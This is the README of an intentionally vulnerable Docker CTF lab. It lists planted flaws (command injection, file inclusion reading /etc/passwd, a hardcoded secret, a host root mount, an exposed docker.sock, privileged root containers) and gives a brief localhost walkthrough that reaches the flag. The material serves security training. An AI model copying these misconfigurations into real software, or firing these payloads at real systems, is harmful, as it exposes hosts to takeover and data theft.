# 🔥 Vulnerable Docker Lab (CTF Style)
A deliberately vulnerable Docker-based web application designed for **learning Docker security, container exploitation, and real-world misconfigurations**.

> ⚠️ This project is intentionally insecure. Do NOT deploy in production.
---
# 🎯 Objectives
* Practice **Docker security testing**
* Exploit **real-world misconfigurations**
* Learn **container escape techniques**
* Understand **DevOps security risks**
---

# 🧱 Lab Architecture

```
Attacker (You)
     ↓
Vulnerable Flask App
     ↓
Misconfigured Docker Container
     ↓
Host System (via volume + docker.sock)
```
---

# 📁 Project Structure
```
vuln-docker-lab/
├── docker-compose.yml
├── Dockerfile
├── app.py
└── flag.txt
```

---

# 🚀 Getting Started

## 1. Clone the Repository

```bash
git clone https://github.com/your-username/vuln-docker-lab.git
cd vuln-docker-lab
```

---

## 2. Run the Lab

```bash
docker-compose up --build
```

---

## 3. Access the Application

```
http://localhost:8000
```

---
## FUZZ the url with your favorate fuzzing tool like ffuf , gobuster etc.
# 💣 Vulnerabilities Included

## 🔓 1. Command Injection (RCE)
Endpoint:
```
/run?cmd=<command>
```
Example:
```
/run?cmd=id
```
---
## 🔓 2. Local File Inclusion (LFI)
Endpoint:
```
/read?file=<path>
```
Example:
```
/read?file=/etc/passwd
```
---

## 🔓 3. Hardcoded Secrets

```yaml
environment:
  - AWS_SECRET=SUPERSECRETKEY
```
---
## 🔓 4. Dangerous Volume Mount
```yaml
- /:/host
```
👉 Exposes full host filesystem inside container.
---

## 🔓 5. Docker Socket Exposure

```yaml
- /var/run/docker.sock:/var/run/docker.sock
```

👉 Allows full control over Docker daemon.

---

## 🔓 6. Privileged Container

```yaml
privileged: true
```

👉 Grants extended Linux capabilities.

---

## 🔓 7. Running as Root

```Dockerfile
USER root
```
---
# ⚔️ Exploitation Walkthrough

## Step 1: Command Execution

```
http://localhost:8000/run?cmd=id
```

---

## Step 2: Enumerate Filesystem

```
/run?cmd=ls /
```

---

## Step 3: Discover Host Mount

```
/run?cmd=ls /host
```

---

## Step 4: Read Host Files

```
/run?cmd=cat /host/root/flag.txt
```

---

## 🏁 Flag

```
FLAG{docker_escape_master}
```

---

# 🧠 Learning Outcomes

* Docker misconfiguration risks
* Container escape techniques
* Sensitive data exposure
* Privilege escalation
* Real-world bug bounty scenarios

---

# ⚠️ Disclaimer

This lab is for **educational purposes only**.

Do NOT:

* Run on public servers
* Expose to the internet
* Use in production environments

---

# 🚀 Future Improvements

* Add Kubernetes version
* Multi-container attack chain
* Reverse shell scenarios
* Advanced container escape (cgroups, namespaces)

---

# 👨‍💻 Author

Created for learning **Docker Security & Bug Bounty Hunting**

---

# ⭐ Support

If you find this useful:

* Star ⭐ the repo
* Share with others
* Contribute more vulnerable labs 😈

---
